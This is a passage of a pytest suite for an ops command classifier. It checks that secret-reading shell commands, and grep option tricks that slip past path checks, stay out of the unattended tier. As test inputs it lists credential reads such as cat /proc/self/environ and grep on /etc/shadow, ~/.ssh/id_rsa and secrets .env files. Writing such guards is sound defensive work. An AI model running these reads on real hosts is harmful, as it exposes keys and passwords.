        ops_daily.classify_action("systemctl list-timers 'zcrypto-*'", host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS
    )
    assert (
        ops_daily.classify_action("systemctl list-units 'zcrypto-*.service' --all", host="ops", resolve=_identity)
        is ops_daily.Tier.AUTONOMOUS
    )
    assert ops_daily.classify_action("systemctl restart alloy", host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS


@pytest.mark.parametrize(
    "cmd",
    [
        "sudo cat /proc/1234/environ",
        "cat /proc/self/environ",
        "grep -r KRAKEN /proc/",
        "cat /sys/class/net/eth0/address",
        "sudo cat /etc/systemd/system/zcrypto-engine.service",
        "cat /var/logsecret/keys.txt",
    ],
)
def test_a_read_safe_root_holds_only_what_was_checked(cmd):
    """A read-safe root holds only what was checked: `cat /proc/<pid>/environ` prints the engine's
    live Kraken trade key, and a unit file can carry `Environment=` inline, so only journald's own
    config is listed -- and a root ending in `/` is not widened by a sibling that merely starts with
    its letters."""
    assert ops_daily.classify_action(cmd, host="zcrypto", resolve=_identity) is ops_daily.Tier.PREPARED


@pytest.mark.parametrize(
    "cmd",
    [
        "grep -e KRAKEN /opt/zcrypto-capture/logship-secrets.env",
        "grep -e . /opt/zcrypto-capture/logship-secrets.env",
        "sudo grep -e x /home/deploy/.ssh/id_rsa",
        "grep -e X /etc/shadow",
        "grep -in -e ADMIN /etc/zcrypto-ops/alloy/alloy-secrets.env",
        # operand 0 is the secret and operand 1 is safe, so skipping operand 0 passed the command
        "grep -e X /etc/shadow /var/log/syslog",
        "grep --regexp=X /etc/shadow",
        "grep -ie X /etc/shadow",
        # A second `-e` takes the first as its pattern, so real grep reads BOTH operands as files and
        # the one the path check skips is the secret.
        "grep -e -e /etc/shadow /var/log/syslog",
    ],
)
def test_grep_e_does_not_turn_the_first_file_into_the_pattern(cmd):
    """`grep -e X /etc/shadow` must stay PREPARED: no grep shape admits an option that takes the
    pattern, so the operand the path check skips is never a file."""
    assert ops_daily.classify_action(cmd, host="zcrypto", resolve=_identity) is ops_daily.Tier.PREPARED


def test_the_greps_the_runbooks_actually_run():
    for cmd in (
        "grep -rE '^Storage=' /etc/systemd/journald.conf /etc/systemd/journald.conf.d/",
        "grep -A3 group_add /etc/zcrypto-ops/alloy/compose.yaml",
        "sudo docker logs grafana-alloy --since 1h 2>&1 | grep -iE 'collector|error'",
    ):
        assert ops_daily.classify_action(cmd, host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS, cmd


def test_the_R_spelling_of_a_recursion_classifies_prepared():
    """Three commands carrying `-R` classify PREPARED while their `-r` twins stay AUTONOMOUS. The
    universal behind these three is the shape sweep below; neither says anything about an operand
    that is itself a symlink, which `-r` and a bare `grep` read through just as `-R` does."""
    safe = "'^Storage=' /etc/systemd/journald.conf /etc/systemd/journald.conf.d/"
    for refused, passing in (
        (f"grep -RE {safe}", f"grep -rE {safe}"),
        ("grep -R Storage /var/log/", "grep -r Storage /var/log/"),
        ("grep -sRah X /var/log/", "grep -srah X /var/log/"),
    ):
        assert ops_daily.classify_action(refused, host="ops", resolve=_identity) is ops_daily.Tier.PREPARED, refused
        assert ops_daily.classify_action(passing, host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS, passing


@pytest.mark.parametrize(
    ("refused", "passing"),
    [
        # A recursion switch reads a tree no operand names.
        ("grep -r SECRET", "grep -r SECRET /var/log/"),
        # ugrep recurses on an `--include` whose glob holds a `/`, so an admitted FILTER flag reaches
        # that same tree with no recursion switch anywhere in the command.
        ("grep --include='sub/' SECRET", "grep --include='sub/' SECRET /var/log/"),
        ("grep --include='**/*.conf' SECRET", "grep --include='**/*.conf' SECRET /var/log/"),
        # No switch at all: with no file and no stage before it, grep reads a stdin the pass never
        # supplies.
        ("grep SECRET", "grep SECRET /var/log/syslog"),
        ("cat", "cat /var/log/syslog"),
    ],
)
def test_a_first_stage_content_head_naming_no_file_is_refused(refused, passing):
    """A first-stage `cat` or `grep` with an empty file list is PREPARED, and the same command naming
    a read-safe file is AUTONOMOUS: what decides is the file list, never which flag was spelled."""
    assert ops_daily.classify_action(refused, host="ops", resolve=_identity) is ops_daily.Tier.PREPARED, refused
    assert ops_daily.classify_action(passing, host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS, passing


@pytest.mark.parametrize(
    ("flag", "spec", "cmd"),
    [
        ("--recursive", None, "grep --recursive SECRET"),
        # `-d recurse` recurses where GNU grep reads it, and takes its mode as a separate word.
        ("-d", ops_daily._NAME, "grep -d recurse SECRET"),
    ],
)
def test_the_refusal_reads_the_file_list_and_not_the_flag_table(monkeypatch, flag, spec, cmd):
    """A grep shape widened to admit a recursion flag no real shape takes still refuses the command
    when it names no file, and still passes it when it names a read-safe one."""
    for unwidened in (cmd, f"{cmd} /var/log/"):
        assert ops_daily.classify_action(unwidened, host="ops", resolve=_identity) is ops_daily.Tier.PREPARED, (
            f"unwidened: {unwidened}"
        )
    widened = tuple(
        dataclasses.replace(shape, flags={**shape.flags, flag: spec}) if shape.head == ("grep",) else shape
        for shape in ops_daily._FIRST_STAGE_SHAPES
    )
    monkeypatch.setattr(ops_daily, "_FIRST_STAGE_SHAPES", widened)
    assert ops_daily.classify_action(cmd, host="ops", resolve=_identity) is ops_daily.Tier.PREPARED, cmd
    assert ops_daily.classify_action(f"{cmd} /var/log/", host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS, cmd


def test_no_shape_table_admits_a_content_head_reading_outside_the_safe_roots(monkeypatch):
    """A table is DISCOVERED off the module, never listed here, and each is given in turn a grep shape
    carrying a `-m` no real shape admits -- the read that reaches `/etc/shadow` stays PREPARED wherever
    the stage it rides sits, and the same read under `/var/log/` passes, so the refusal is the veto's
    and not the injection failing to match."""
    tables = sorted(name for name in vars(ops_daily) if name.endswith("_SHAPES"))
    print("shape tables discovered on ops_daily:", tables)
    assert tables, "no shape table discovered -- the sweep, not the classifier, is what failed"
    injected = ops_daily._Shape(
        ("grep",),
        {"-m": ops_daily._INT},
        arity=(1, 2),
        classes=(ops_daily._PATTERN, ops_daily._FILEREF),
    )
    # The first stage and a pipeline stage are matched against different tables, so the same read is
    # put in both positions: whichever table a name turns out to hold, one of the two consults it.
    positions = ("grep -m 5 X {}", "docker ps | grep -m 5 X {}")
    for name in tables:
        monkeypatch.setattr(ops_daily, name, getattr(ops_daily, name) + (injected,))
        for position in positions:
            cmd = position.format("/etc/shadow")
            assert ops_daily.classify_action(cmd, host="ops", resolve=_identity) is ops_daily.Tier.PREPARED, (name, cmd)
        assert any(
            ops_daily.classify_action(position.format("/var/log/syslog"), host="ops", resolve=_identity)
            is ops_daily.Tier.AUTONOMOUS
            for position in positions
        ), f"{name}: the injected shape matched no stage, so the refusals above prove nothing"
        monkeypatch.undo()


@pytest.mark.parametrize(
    "cmd",
    [
        "cat /etc/systemd/journald.conf.evil",
        "cat /etc/zcrypto-ops/alloy/compose.yamlxsecrets.env",
        "cat /etc/zcrypto-ops/alloy/compose.yaml.bak",
        "cat /etc/machine-id-backup/secrets",
    ],
)
def test_a_single_file_root_does_not_admit_names_that_extend_it(cmd):
    """A file root matches EXACTLY: `/etc/zcrypto-ops/alloy/` holds alloy-secrets.env beside the
    compose file it lists, so a `compose.yaml.bak` admitted by prefix would be a door onto that
    directory."""
    assert ops_daily.classify_action(cmd, host="ops", resolve=_identity) is ops_daily.Tier.PREPARED


def test_the_exact_file_roots_still_read():
    for cmd in (
        "grep -rE '^Storage=' /etc/systemd/journald.conf /etc/systemd/journald.conf.d/",
        "grep -A3 group_add /etc/zcrypto-ops/alloy/compose.yaml",
        "cat /etc/machine-id",
    ):
        assert ops_daily.classify_action(cmd, host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS, cmd


def test_every_directory_read_root_ends_in_a_slash():
    """A `_READ_SAFE_DIRS` entry added without its trailing slash silently becomes a prefix again and
    admits every sibling whose name merely extends it -- so dirs end in `/` and files never do."""
    assert all(root.endswith("/") for root in ops_daily._READ_SAFE_DIRS), ops_daily._READ_SAFE_DIRS
    assert not any(f.endswith("/") for f in ops_daily._READ_SAFE_FILES), ops_daily._READ_SAFE_FILES


# grep takes its pattern from somewhere other than operand 0 through these options and no others --
# its own closed set, `-e`/`--regexp` naming the pattern and `-f`/`--file` a file holding it. Each is
# probed alone, a long one with its value attached, and a short one inside a two-letter cluster.
_GREP_PATTERN_SOURCES = ("-e", "--regexp", "-f", "--file")
_GREP_PATTERN_SOURCE_TOKENS = [
    *(
        [source, f"{source}=X"]
        if source.startswith("--")
        else [source, *(f"-{source[1]}{c}" for c in string.ascii_letters), *(f"-{c}{source[1]}" for c in string.ascii_letters)]
    )
    for source in _GREP_PATTERN_SOURCES
]


def _shape_admits_flag(shape, token: str) -> bool:
    """Whether `_match_shape` would consume `token` as a flag of `shape` rather than as an operand."""
    return token.partition("=")[0] in shape.flags or bool(shape.short and re.fullmatch(shape.short, token))


def test_no_grep_shape_admits_a_pattern_source_option():
    """`_reads_only_safe_paths` skips grep's operand 0 as its pattern: in every table discovered off
    the module, no grep shape admits a probed spelling of grep's pattern-source options."""
    tables = sorted(name for name in vars(ops_daily) if name.endswith("_SHAPES"))
    assert tables, "no shape table discovered -- the sweep, not the classifier, is what failed"
    greps = [(name, shape) for name in tables for shape in getattr(ops_daily, name) if shape.head == ("grep",)]
    assert greps, f"no grep shape discovered in {tables} -- the sweep, not the classifier, is what failed"
    admitted = [(name, token) for name, shape in greps for token in _GREP_PATTERN_SOURCE_TOKENS if _shape_admits_flag(shape, token)]
    assert not admitted, (
        f"grep shapes admitting a pattern-source option: {admitted} -- such an option takes the pattern, "
        "leaving a FILE at the operand `_reads_only_safe_paths` skips"
    )


# `-R` on both binaries and `-S` on ugrep follow a symlink met while descending a spelled directory,
# where `-r` does not, so the letter reads a file no operand names. Three commands are not the claim,
# and neither is one spelling: the sweep runs over every grep shape the module discovers, and the
# two-character forms catch a cluster that gains the letter only in company.
_GREP_DEREFERENCING_TOKENS = [
    *(f"-{d}" for d in "RS"),
    *(f"-{d}{c}" for d in "RS" for c in string.ascii_letters),
    *(f"-{c}{d}" for d in "RS" for c in string.ascii_letters),
]
# Long forms are read as a PREFIX, not as a list: GNU accepts every unambiguous abbreviation of
# `--dereference-recursive`, and ugrep spells the same hazard `--dereference` and
# `--dereference-files`, so no enumeration of them can be complete and one prefix holds them all.
_GREP_DEREFERENCING_PREFIX = "--der"


def _grep_shapes():
    tables = sorted(name for name in vars(ops_daily) if name.endswith("_SHAPES"))
    assert tables, "no shape table discovered -- the sweep, not the classifier, is what failed"
    found = [(name, i, shape) for name in tables for i, shape in enumerate(getattr(ops_daily, name)) if shape.head == ("grep",)]
    assert found, f"no grep shape discovered in {tables} -- the sweep, not the classifier, is what failed"
    return found


def test_no_grep_shape_admits_a_dereferencing_option():
    """No grep shape the module exposes admits a probed short spelling, or any `--der...` long one."""
    admitted = [
        (name, i, token)
        for name, i, shape in _grep_shapes()
        for token in _GREP_DEREFERENCING_TOKENS
        if _shape_admits_flag(shape, token)
    ]
    admitted += [
        (name, i, flag) for name, i, shape in _grep_shapes() for flag in shape.flags if flag.startswith(_GREP_DEREFERENCING_PREFIX)
    ]
    assert not admitted, (
        f"grep shapes admitting a dereferencing option: {admitted} -- such a flag follows a symlink "
        "met below the operand, reading a file the spelled-path check never sees"
    )


# The surface itself is pinned, so a flag or cluster added to a grep shape reds here and is justified
# where it is read rather than merely typed into the table. Keyed by POSITION, not by table name:
# `_matches` returns the FIRST shape that matches, so a second grep shape inserted ahead of the
# pinned one decides, and a name-keyed pin would keep only the last.
_GREP_SHAPE_SURFACE = [
    ("_FILTER_SHAPES", 6, ("-A", "-B", "-C"), r"-[iEvnoclqFwxa]{1,8}|-[ABC]\d{1,3}"),
    ("_FIRST_STAGE_SHAPES", 22, ("--include", "-A", "-B", "-C"), r"-[iEvnoclqrFwxsah]{1,8}|-[ABC]\d{1,3}"),
]


def test_the_grep_shapes_admit_exactly_the_pinned_surface():
    """Every grep shape the module exposes, in its own table position, admits exactly what is pinned."""
    surface = [(name, i, tuple(sorted(shape.flags)), shape.short) for name, i, shape in _grep_shapes()]
    assert surface == _GREP_SHAPE_SURFACE, (
        f"the grep shapes' admitted surface moved:\n  found:  {surface}\n  pinned: {_GREP_SHAPE_SURFACE}\n"
        "a widened surface is a new class of command the daily pass may run unattended"
    )
